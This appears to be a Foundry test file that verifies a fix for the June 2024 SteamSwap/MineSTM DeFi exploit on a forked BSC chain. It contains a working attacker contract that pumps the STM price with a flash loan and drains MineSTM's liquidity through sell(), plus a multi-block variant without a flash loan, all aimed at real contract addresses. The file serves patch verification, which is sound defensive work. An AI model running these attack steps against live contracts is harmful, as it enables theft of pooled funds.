// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the SteamSwap / MineSTM (June 2024) exploit.
//
// The fix (patch/fix.diff): MineSTM.sell() no longer burns MineSTM's own LP in an amount
// sized from the pair's spot STM reserve and pays the proceeds to the caller. It sells the
// caller's STM through the pair with the contract's existing `stu()` helper, so the seller
// gets the AMM price with its price impact and MineSTM's LP is never touched. Pumping the
// price and then calling sell() becomes a round trip through the pool, which can only lose
// the swap fees. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/MineSTM.sol) compiled with the on-chain contract's exact compiler settings;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-06-SteamSwap_exp -vv

interface ISSToken {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface ISSPair {
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface ISSV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface ISSRouter {
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface ISSMineSTM {
    function updateAllowance() external;
    function sell(uint256 amount) external;
}

address constant CAKE_LP = 0x2E45AEf311706e12D48552d0DaA8D9b8fb764B1C;
address constant PANCAKE_V3_POOL = 0x92b7807bF19b7DDdf89b706143896d05228f3121;
address constant PANCAKE_ROUTER = 0x0ff0eBC65deEe10ba34fd81AfB6b95527be46702;
address constant BUSD = 0x55d398326f99059fF775485246999027B3197955;
address constant STM = 0xBd0DF7D2383B1aC64afeAfdd298E640EfD9864e0;
address constant MINE_STM = 0xb7D0A1aDaFA3e9e8D8e244C20B6277Bee17a09b6;

/// The DeFiHackLabs attack from test/SteamSwap_exp.sol (which runs inline in the test
/// contract), moved into its own contract so it can run against both versions.
contract SteamSwapAttacker {
    function run() external {
        ISSPair(CAKE_LP).sync();
        uint256 amount0 = 500_000_000_000_000_000_000_000;
        ISSV3Pool(PANCAKE_V3_POOL).flash(address(this), amount0, 0, "");
    }

    function pancakeV3FlashCallback(uint256, uint256, bytes memory) external {
        ISSToken(BUSD).approve(PANCAKE_ROUTER, type(uint256).max);

        uint256 balance = ISSToken(BUSD).balanceOf(address(this));
        address[] memory path = new address[](2);
        path[0] = BUSD;
        path[1] = STM;
        ISSRouter(PANCAKE_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            balance, 0, path, address(this), 1_717_695_757
        );
        ISSMineSTM(MINE_STM).updateAllowance();
        ISSToken(STM).approve(MINE_STM, type(uint256).max);

        ISSMineSTM(MINE_STM).sell(788_457_284_784_675_531_947_146);
        ISSMineSTM(MINE_STM).sell(58_404_243_317_383_372_736_827);
        ISSMineSTM(MINE_STM).sell(4_326_240_245_732_101_684_211);
        ISSMineSTM(MINE_STM).sell(32_046_224_042_460_012_475);

        ISSToken(BUSD).transfer(PANCAKE_V3_POOL, 500_050_000_000_000_000_000_000);
    }
}

contract SteamSwapPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xb7d0a1adafa3e9e8d8e244c20b6277bee17a09b6.hex";

    // STMERC20 lets only whitelisted senders transfer STM into the inner pair
    // (`_isInnerRouterOwnerShips`, mapping at slot 6). MineSTM is whitelisted on-chain at the
    // fork block (it adds liquidity in lpMint): `cast storage` of this slot at block 39,381,373
    // returns 1. The sparse anvil_state.json never captured the slot because the original
    // sell() never sends STM to the pair, so it is restored here (and in the Playground overlay
    // via storageOverrides).
    bytes32 constant MINESTM_WHITELIST_SLOT = 0x63de875d4186b732b221ee7650ec797d5f92568855707932114313ce25169e18;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 39_381_373);
        vm.store(STM, MINESTM_WHITELIST_SLOT, bytes32(uint256(1)));
        vm.label(MINE_STM, "MineSTM");
        vm.label(CAKE_LP, "Cake_LP");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(MINE_STM, code);
    }

    function _newAttacker() internal returns (SteamSwapAttacker) {
        return new SteamSwapAttacker{salt: bytes32(uint256(0x5733))}();
    }

    /// Control: the unpatched MineSTM's LP is drained into the attacker (same attack, same fork block).
    function test_vulnerable_lpDrained() public {
        uint256 lpBefore = ISSPair(CAKE_LP).balanceOf(MINE_STM);
        SteamSwapAttacker attacker = _newAttacker();
        attacker.run();
        uint256 profit = ISSToken(BUSD).balanceOf(address(attacker));
        uint256 lpAfter = ISSPair(CAKE_LP).balanceOf(MINE_STM);
        emit log_named_decimal_uint("vulnerable: attacker BUSD profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: MineSTM LP before", lpBefore, 18);
        emit log_named_decimal_uint("vulnerable: MineSTM LP after", lpAfter, 18);
        assertGt(profit, 90_000 ether, "vulnerable MineSTM should be drained");
        assertLt(lpAfter, lpBefore / 100, "vulnerable MineSTM loses ~all of its LP");
    }

    /// The patched contract: the same attack. sell() now swaps the attacker's STM back into
    /// the pair, which returns less BUSD than the 500,000 the attacker paid for it, so the
    /// flash-loan repayment fails and the whole transaction reverts. MineSTM keeps its LP.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 lpBefore = ISSPair(CAKE_LP).balanceOf(MINE_STM);
        (uint112 r0Before, uint112 r1Before,) = ISSPair(CAKE_LP).getReserves();
        uint256 poolBusdBefore = ISSToken(BUSD).balanceOf(PANCAKE_V3_POOL);

        SteamSwapAttacker attacker = _newAttacker();
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        uint256 lpAfter = ISSPair(CAKE_LP).balanceOf(MINE_STM);
        (uint112 r0After, uint112 r1After,) = ISSPair(CAKE_LP).getReserves();
        emit log_named_decimal_uint("patched: attacker BUSD", ISSToken(BUSD).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: MineSTM LP before", lpBefore, 18);
        emit log_named_decimal_uint("patched: MineSTM LP after", lpAfter, 18);
        assertEq(ISSToken(BUSD).balanceOf(address(attacker)), 0, "attacker gains no BUSD");
        assertEq(lpAfter, lpBefore, "MineSTM keeps all of its LP");
        assertEq(r0After, r0Before, "pool BUSD reserve untouched");
        assertEq(r1After, r1Before, "pool STM reserve untouched");
        assertEq(ISSToken(BUSD).balanceOf(PANCAKE_V3_POOL), poolBusdBefore, "flash lender untouched");
    }

    /// The same steps without the flash loan, so the numbers can be inspected: sync the pair,
    /// buy STM with 500,000 BUSD, make the PoC's four sell() calls, then sell all remaining STM.
    /// The swap-through sell() returns less BUSD than was spent.
    function test_patched_sameStepsNoProfit() public {
        _applyPatch();
        ISSMineSTM(MINE_STM).updateAllowance();
        address attacker = makeAddr("attacker");
        deal(BUSD, attacker, 500_000 ether);
        uint256 lpBefore = ISSPair(CAKE_LP).balanceOf(MINE_STM);

        ISSPair(CAKE_LP).sync();
        vm.startPrank(attacker);
        _buyStm(500_000 ether, attacker);
        emit log_named_decimal_uint("patched steps: STM bought", ISSToken(STM).balanceOf(attacker), 18);
        ISSToken(STM).approve(MINE_STM, type(uint256).max);
        ISSMineSTM(MINE_STM).sell(788_457_284_784_675_531_947_146);
        ISSMineSTM(MINE_STM).sell(58_404_243_317_383_372_736_827);
        ISSMineSTM(MINE_STM).sell(4_326_240_245_732_101_684_211);
        ISSMineSTM(MINE_STM).sell(32_046_224_042_460_012_475);
        emit log_named_decimal_uint("patched steps: BUSD after the PoC's four sells", ISSToken(BUSD).balanceOf(attacker), 18);
        ISSMineSTM(MINE_STM).sell(ISSToken(STM).balanceOf(attacker));
        vm.stopPrank();

        uint256 busdOut = ISSToken(BUSD).balanceOf(attacker);
        emit log_named_decimal_uint("patched steps: BUSD after selling everything", busdOut, 18);
        assertLt(busdOut, 500_000 ether, "selling back through the pool returns less than was paid");
        assertEq(ISSToken(STM).balanceOf(attacker), 0, "attacker holds no STM");
        assertEq(ISSPair(CAKE_LP).balanceOf(MINE_STM), lpBefore, "MineSTM keeps all of its LP");
    }

    /// Control for the multi-block variant: without a flash loan, buy STM with 100,000 BUSD in
    /// one block, then call sell() once per later block. The original sell() still drains
    /// MineSTM's LP at the pumped spot price (no arbitrage can bring it down: only whitelisted
    /// senders may send STM into the pair).
    function test_vulnerable_multiBlockDrain() public {
        (uint256 busdOut, uint256 stmLeft, uint256 lpBefore, uint256 lpAfter) = _multiBlockPumpAndSell();
        emit log_named_decimal_uint("vulnerable multi-block: BUSD out (100,000 in)", busdOut, 18);
        emit log_named_decimal_uint("vulnerable multi-block: STM left", stmLeft, 18);
        emit log_named_decimal_uint("vulnerable multi-block: MineSTM LP before", lpBefore, 18);
        emit log_named_decimal_uint("vulnerable multi-block: MineSTM LP after", lpAfter, 18);
        assertGt(busdOut, 150_000 ether, "the original sell() pays out far more than was spent");
        assertLt(lpAfter, lpBefore / 100, "MineSTM's LP is drained across blocks");
    }

    /// The same multi-block pump-then-sell against the patched code returns less than it cost
    /// and leaves MineSTM's LP untouched.
    function test_patched_multiBlockNoProfit() public {
        _applyPatch();
        (uint256 busdOut, uint256 stmLeft, uint256 lpBefore, uint256 lpAfter) = _multiBlockPumpAndSell();
        emit log_named_decimal_uint("patched multi-block: BUSD out (100,000 in)", busdOut, 18);
        emit log_named_decimal_uint("patched multi-block: STM left", stmLeft, 18);
        emit log_named_decimal_uint("patched multi-block: MineSTM LP before", lpBefore, 18);
        emit log_named_decimal_uint("patched multi-block: MineSTM LP after", lpAfter, 18);
        assertLt(busdOut, 100_000 ether, "no profit: selling back through the pool returns less than was paid");
        assertEq(stmLeft, 0, "all STM was sold, so BUSD out is the whole value");
        assertEq(lpAfter, lpBefore, "MineSTM keeps all of its LP");
    }

    /// The patch keeps sell() working: an STM holder sells through the pair and receives
    /// exactly the router's quote for their STM; MineSTM's LP and STM balance do not change.
    function test_patched_honestSell() public {
        _applyPatch();
        ISSMineSTM(MINE_STM).updateAllowance(); // public; approves the router to move MineSTM's STM
        address alice = makeAddr("alice");
        deal(BUSD, alice, 1_000 ether);

        vm.startPrank(alice);
        _buyStm(1_000 ether, alice);
        uint256 stm = ISSToken(STM).balanceOf(alice);
        assertGt(stm, 0, "alice bought STM");
        ISSToken(STM).approve(MINE_STM, type(uint256).max);
        vm.stopPrank();

        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        address[] memory path = new address[](2);
        path[0] = STM;
        path[1] = BUSD;
        uint256 quote = ISSRouter(PANCAKE_ROUTER).getAmountsOut(stm, path)[1];
        uint256 lpBefore = ISSPair(CAKE_LP).balanceOf(MINE_STM);
        uint256 mineStmBefore = ISSToken(STM).balanceOf(MINE_STM);

        vm.prank(alice);
        ISSMineSTM(MINE_STM).sell(stm);

        uint256 busdOut = ISSToken(BUSD).balanceOf(alice);
        emit log_named_decimal_uint("honest: STM sold", stm, 18);
        emit log_named_decimal_uint("honest: BUSD received", busdOut, 18);
        assertEq(busdOut, quote, "alice receives the router's quote for her STM");
        assertEq(ISSToken(STM).balanceOf(alice), 0, "all of alice's STM was sold");
        assertEq(ISSPair(CAKE_LP).balanceOf(MINE_STM), lpBefore, "MineSTM's LP is not used");
        assertEq(ISSToken(STM).balanceOf(MINE_STM), mineStmBefore, "MineSTM passes the STM straight to the pair");
        assertLt(busdOut, 1_000 ether, "a buy-then-sell round trip pays the two swap fees");
        assertGt(busdOut, 990 ether, "and only about that");
    }

    function _buyStm(uint256 busdIn, address to) internal {
        ISSToken(BUSD).approve(PANCAKE_ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = BUSD;
        path[1] = STM;
        ISSRouter(PANCAKE_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            busdIn, 0, path, to, block.timestamp
        );
    }

    /// Buy STM with 100,000 BUSD in block N; in each of the next blocks call sell() with all
    /// the STM held, capped at what MineSTM's remaining LP can cover at the current reserve.
    function _multiBlockPumpAndSell()
        internal
        returns (uint256 busdOut, uint256 stmLeft, uint256 lpBefore, uint256 lpAfter)
    {
        ISSMineSTM(MINE_STM).updateAllowance();
        address bob = makeAddr("bob");
        deal(BUSD, bob, 100_000 ether);
        lpBefore = ISSPair(CAKE_LP).balanceOf(MINE_STM);

        vm.startPrank(bob);
        _buyStm(100_000 ether, bob);
        ISSToken(STM).approve(MINE_STM, type(uint256).max);
        vm.stopPrank();

        for (uint256 i = 0; i < 6; i++) {
            vm.roll(block.number + 1);
            vm.warp(block.timestamp + 3);
            uint256 bal = ISSToken(STM).balanceOf(bob);
            if (bal == 0) break;
            (, uint112 r1,) = ISSPair(CAKE_LP).getReserves();
            uint256 lp = ISSPair(CAKE_LP).balanceOf(MINE_STM);
            uint256 cap = lp * 2 * uint256(r1) / ISSPair(CAKE_LP).totalSupply();
            uint256 amt = bal < cap ? bal : cap;
            if (amt * ISSPair(CAKE_LP).totalSupply() / (2 * uint256(r1)) == 0) break; // nothing left to burn
            vm.prank(bob);
            ISSMineSTM(MINE_STM).sell(amt);
        }
        busdOut = ISSToken(BUSD).balanceOf(bob);
        stmLeft = ISSToken(STM).balanceOf(bob);
        lpAfter = ISSPair(CAKE_LP).balanceOf(MINE_STM);
    }
}
